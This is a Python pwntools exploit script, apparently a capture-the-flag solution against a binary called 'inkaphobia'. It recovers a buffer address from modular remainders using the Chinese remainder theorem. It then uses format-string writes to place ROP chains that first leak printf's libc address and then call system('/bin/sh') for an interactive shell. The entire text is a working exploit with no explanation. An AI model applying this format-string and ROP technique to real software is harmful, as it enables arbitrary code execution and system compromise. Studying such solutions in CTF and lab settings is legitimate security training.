from pwn import *
from sympy.ntheory.modular import crt

context.arch = "amd64"

elf = ELF("./inkaphobia")
libc = ELF("./libc.so.6")
rop = ROP(elf)
#conn = process(["strace", "-o", "strace.out", "./inkaphobia"])
conn = elf.process()

primes = [101, 103, 107, 109, 113, 127]

def get_remainder(num):
  conn.recvuntil(":")
  conn.sendline(str(num))
  conn.recvuntil(":")
  rem = int(conn.recvline().strip())
  log.info(f"addr ≡ {rem} (mod {num})")
  return rem

conn.recvline()
remainders = []
for prime in primes:
  remainders.append(get_remainder(prime))

res = crt(primes, remainders)

buf_addr = [res[0]+res[1]*n for n in range(1, 1000) if hex(res[0]+res[1]*n)[0:4]=="0x7f"][0]
log.info("Address of format string buf: " + hex(buf_addr))
conn.recvline()

writes_l = [
  rop.find_gadget(["ret"])[0],
  rop.find_gadget(["pop rdi", "ret"])[0],
  elf.got["printf"],
  elf.symbols["printf"],
  rop.find_gadget(["ret"])[0],
  elf.symbols["main"],
]

writes = {}

for n, addr in enumerate(writes_l):
  writes[buf_addr+540+n*8] = addr

payload = fmtstr_payload(8, writes)

conn.sendline(payload)
printf = u64(conn.recvuntil("Welcome")[-13:-7] + b"\x00\x00")
log.info("printf(): " + hex(printf))
libc.address = printf - libc.symbols["printf"]
log.info("libc base: " + hex(libc.address))

remainders = []
for prime in primes:
  remainders.append(get_remainder(prime))

res = crt(primes, remainders)

buf2_addr = [res[0]+res[1]*n for n in range(1, 1000) if hex(res[0]+res[1]*n)[0:4]=="0x7f"][0]
log.info("Address of second format string buf: " + hex(buf2_addr))
conn.recvline()

writes_l = [
  rop.find_gadget(["ret"])[0],
  rop.find_gadget(["pop rdi", "ret"])[0],
  next(libc.search(b"/bin/sh")),
  libc.symbols["system"]
]

writes = {}

for n, addr in enumerate(writes_l):
  writes[buf2_addr+540+n*8] = addr

print(len(payload))
payload = fmtstr_payload(8, writes)
conn.sendline(payload)

conn.sendline("echo end")
conn.recvuntil("end\n")

conn.interactive()

